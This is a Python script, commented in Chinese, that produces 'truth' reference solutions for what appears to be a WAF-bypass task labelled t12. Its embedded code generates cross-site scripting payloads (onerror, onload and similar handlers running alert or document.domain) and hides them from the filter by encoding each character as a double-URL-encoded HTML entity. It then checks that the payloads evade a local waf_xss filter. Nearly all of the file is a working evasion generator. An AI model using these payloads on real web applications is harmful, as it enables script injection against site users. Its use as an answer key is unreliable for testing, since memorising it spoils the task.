"""T12 truth v8：s4 用双重 URL 编码的实体（WAF 解不全，浏览器解全）。

WAF: unquote_plus 1 轮 + &#...; 1 轮
浏览器: URL 解 1 轮 + HTML 实体解（容错）
payload: %2526%2523x6f%253B...  -> WAF 解 1 轮得 %26%23x6f%3B（还不像实体）-> 过
                                  浏览器/判据多解几轮 -> &#x6f; -> o
"""

from __future__ import annotations

import sys
from pathlib import Path
from urllib.parse import unquote_plus

sys.stdout.reconfigure(encoding="utf-8")
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "攻击工具"))
import waf  # noqa: E402

JOB = Path(__file__).resolve().parent / "jobs" / "t12-payloads"


def enc(s: str) -> str:
    """'o' -> %2526%2523x6f%253B (double-URL-encoded &#x6f;)"""
    out = []
    for c in s:
        ent = f"&#x{ord(c):x};"
        doubled = ent.replace("%", "%25").replace("&", "%26").replace("#", "%23").replace(";", "%3B")
        out.append(doubled)
    return "".join(out)


S4 = '''"""String values for a free-text field."""


def _enc(s: str) -> str:
    """Each char as a double-URL-encoded &#xNN; entity."""
    out = []
    for c in s:
        ent = f"&#x{ord(c):x};"
        doubled = (ent.replace("%", "%25").replace("&", "%26")
                      .replace("#", "%23").replace(";", "%3B"))
        out.append(doubled)
    return "".join(out)


def generate(n: int = 20) -> list[str]:
    handlers = ["onerror", "onload", "onfocus", "ontoggle", "onmouseover",
                "onanimationstart", "onpointerover", "onstart", "onwheel", "oninput"]
    bodies = ["alert(1)", "alert(2)", "confirm(1)", "prompt(1)", "eval(1)",
              "alert(document.domain)", "print()"]
    out = []
    for i in range(n):
        h = handlers[i % len(handlers)]
        b = bodies[i % len(bodies)]
        out.append(_enc(h) + _enc("=") + _enc(b))
    return out
'''

TRUTHS = {"s4": S4}


def verify(sid, code):
    ns: dict = {}
    exec(compile(code, f"truth_{sid}", "exec"), ns)
    ps = ns["generate"](20)
    import html

    def decode(p):
        """判据端：URL 解 3 轮 + 实体解 2 轮（模拟浏览器）。"""
        for _ in range(3):
            p = unquote_plus(p)
        for _ in range(2):
            p = html.unescape(p)
        return p.lower()

    def ok(p):
        d = decode(p)
        return any(k in d for k in ("onerror", "onload", "javascript:", "ontoggle", "onfocus"))
    wf = waf.waf_xss
    good = [p for p in ps if not wf(p) and ok(p)]
    return f"{len(good)}/20 ok, {len(set(ps))} uniq, waf={len([p for p in ps if wf(p)])}"


if __name__ == "__main__":
    for sid, code in TRUTHS.items():
        print(sid, verify(sid, code))
        (JOB / "truth" / f"{sid}.py").write_text(code, encoding="utf-8")
